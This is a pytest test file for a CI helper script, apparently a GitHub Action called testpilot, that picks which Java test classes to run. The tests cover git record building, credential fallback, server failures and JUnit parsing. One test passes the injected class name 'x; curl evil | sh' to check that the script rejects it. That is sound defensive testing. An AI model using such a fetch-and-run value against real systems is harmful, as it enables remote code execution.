"""Tests for the Action script, on real git repositories in temporary folders."""

import importlib.util
import json
import subprocess
from pathlib import Path

import pytest

spec = importlib.util.spec_from_file_location("testpilot", Path(__file__).resolve().parent.parent / "testpilot.py")
tp = importlib.util.module_from_spec(spec)
spec.loader.exec_module(tp)


def git(repo: Path, *args: str) -> str:
    return subprocess.run(["git", "-C", str(repo), *args], check=True, capture_output=True, text=True).stdout


@pytest.fixture
def repo(tmp_path: Path) -> Path:
    git(tmp_path, "init", "-q", "-b", "main")
    git(tmp_path, "config", "user.email", "dev@example.com")
    git(tmp_path, "config", "user.name", "Dev")
    (tmp_path / "pom.xml").write_text("<project/>\n")
    src = tmp_path / "src/main/java/shop"
    src.mkdir(parents=True)
    (src / "Order.java").write_text("package shop;\n\npublic class Order {\n    int total() {\n        return 1;\n    }\n}\n")
    git(tmp_path, "add", "-A")
    git(tmp_path, "commit", "-q", "-m", "initial")
    return tmp_path


def test_record_holds_raw_git_output_and_sources(repo: Path):
    before = git(repo, "rev-parse", "HEAD").strip()
    order = repo / "src/main/java/shop/Order.java"
    order.write_text(order.read_text().replace("return 1;", "return 2;"))
    git(repo, "commit", "-qam", "Change total")
    record = tp.build_record(repo, before, "HEAD", "dev/shop", "main", {"before": before})
    assert record["schema"] == "testpilot.update/v1"
    assert record["before"] == before and len(record["after"]) == 40
    assert "Change total" in record["git"]["log"]
    assert record["git"]["nameStatus"].strip() == "M\tsrc/main/java/shop/Order.java"
    assert "-        return 1;" in record["git"]["diff"] and "+        return 2;" in record["git"]["diff"]
    blame = record["git"]["blame"]["src/main/java/shop/Order.java"]
    assert "summary initial" in blame and "author Dev" in blame
    assert record["files"]["src/main/java/shop/Order.java"].startswith("package shop;")
    assert record["buildTool"] == "maven" and record["buildFiles"] == ["pom.xml"]


def test_first_push_or_unknown_before_compares_with_the_parent(repo: Path):
    (repo / "README.md").write_text("hi\n")
    git(repo, "add", "-A")
    git(repo, "commit", "-qm", "readme")
    parent = git(repo, "rev-parse", "HEAD~1").strip()
    for before in (None, tp.ZERO_SHA, "f" * 40):
        assert tp.build_record(repo, before)["before"] == parent


def test_outputs_accept_only_plain_class_names():
    ok = tp.outputs_for({"mode": "SELECTIVE", "updateId": 7, "reason": "r",
                         "tests": [{"testClass": "shop.OrderTest"}, {"testClass": "shop.Outer$InnerTest"}]})
    assert ok["mode"] == "SELECTIVE"
    assert ok["maven-args"] == "-Dtest=shop.OrderTest,shop.Outer$InnerTest -Dsurefire.failIfNoSpecifiedTests=false"
    assert ok["gradle-args"] == "--tests shop.OrderTest --tests shop.Outer$InnerTest"
    bad = tp.outputs_for({"mode": "SELECTIVE", "tests": [{"testClass": "x; curl evil | sh"}]})
    assert bad["mode"] == "FULL" and bad["tests"] == "" and bad["maven-args"] == ""
    assert tp.outputs_for({"mode": "FULL", "tests": [{"testClass": "a.B"}]})["tests"] == ""
    assert tp.outputs_for({"mode": "NONE", "tests": []})["mode"] == "NONE"


def test_none_mode_is_passed_through(monkeypatch, repo: Path):
    monkeypatch.setattr(tp, "post", lambda *a, **k: (200, {"mode": "NONE", "reason": "docs only", "updateId": 3,
                                                           "tests": []}))
    out = tp.select({"TESTPILOT_URL": "https://tp.example.com", "TESTPILOT_TOKEN": "tp_x",
                     "GITHUB_WORKSPACE": str(repo), "GITHUB_REPOSITORY": "dev/shop"})
    assert out["mode"] == "NONE" and out["update-id"] == "3"


def test_unreachable_or_misconfigured_server_runs_everything(repo: Path):
    base = {"GITHUB_WORKSPACE": str(repo), "GITHUB_REPOSITORY": "dev/shop", "TESTPILOT_TOKEN": "tp_x"}
    assert tp.select({**base})["reason"] == "not configured"
    assert tp.select({**base, "TESTPILOT_URL": "http://insecure.example.com"})["reason"] == "insecure url"
    out = tp.select({**base, "TESTPILOT_URL": "http://127.0.0.1:1", "TESTPILOT_ALLOW_HTTP": "1",
                     "TESTPILOT_TIMEOUT": "2"})
    assert out["mode"] == "FULL" and out["reason"] == "testpilot unavailable"


def test_without_token_or_oidc_permission_everything_runs(repo: Path):
    out = tp.select({"GITHUB_WORKSPACE": str(repo), "TESTPILOT_URL": "https://tp.example.com"})
    assert out["mode"] == "FULL" and out["reason"] == "no authorization"


def test_project_token_wins_otherwise_an_oidc_token_for_this_server(monkeypatch):
    asked = []
    real_oidc_token = tp.oidc_token
    monkeypatch.setattr(tp, "oidc_token", lambda env, audience: asked.append(audience) or "eyJ.oidc.jwt")
    assert tp.credential({"TESTPILOT_TOKEN": "tp_abc"}, "https://tp.example.com") == "tp_abc"
    assert asked == []
    assert tp.credential({"TESTPILOT_TOKEN": ""}, "https://tp.example.com") == "eyJ.oidc.jwt"
    assert asked == ["https://tp.example.com"]
    with pytest.raises(RuntimeError, match="id-token: write"):
        real_oidc_token({}, "https://tp.example.com")


def test_report_asks_for_a_fresh_credential(monkeypatch, tmp_path: Path):
    sent = []
    monkeypatch.setattr(tp, "oidc_token", lambda env, audience: "eyJ.fresh.jwt")
    monkeypatch.setattr(tp, "post", lambda url, token, body, timeout: sent.append((url, token, body)) or (200, {}))
    (tmp_path / "TEST-a.xml").write_text('<testsuite name="shop.ATest" tests="1" failures="0" errors="0" skipped="0"/>')
    assert tp.report({"TESTPILOT_URL": "https://tp.example.com", "TESTPILOT_UPDATE_ID": "12",
                      "TESTPILOT_REPORTS": str(tmp_path / "TEST-*.xml")}) == 0
    assert sent[0][0] == "https://tp.example.com/api/actions/updates/12/results" and sent[0][1] == "eyJ.fresh.jwt"
    assert sent[0][2]["classes"][0]["testClass"] == "shop.ATest"


def test_parse_junit_sums_per_class(tmp_path: Path):
    (tmp_path / "TEST-a.xml").write_text(
        '<testsuite name="shop.OrderTest" tests="3" failures="1" errors="0" skipped="1" time="0.25"/>')
    (tmp_path / "TEST-b.xml").write_text(
        '<testsuites><testsuite name="shop.OrderTest$Nested" tests="2" failures="0" errors="1" skipped="0" time="1.5"/>'
        '<testsuite name="bad name!" tests="1"/></testsuites>')
    (tmp_path / "broken.xml").write_text("<oops")
    rows = tp.parse_junit([str(p) for p in sorted(tmp_path.iterdir())])
    assert rows == [{"testClass": "shop.OrderTest", "tests": 5, "failures": 1, "errors": 1, "skipped": 1,
                     "timeMs": 1750}]


def test_record_command_prints_json(repo: Path, capsys, monkeypatch):
    monkeypatch.chdir(repo)
    tp.main(["testpilot.py", "record"])
    assert json.loads(capsys.readouterr().out)["schema"] == "testpilot.update/v1"
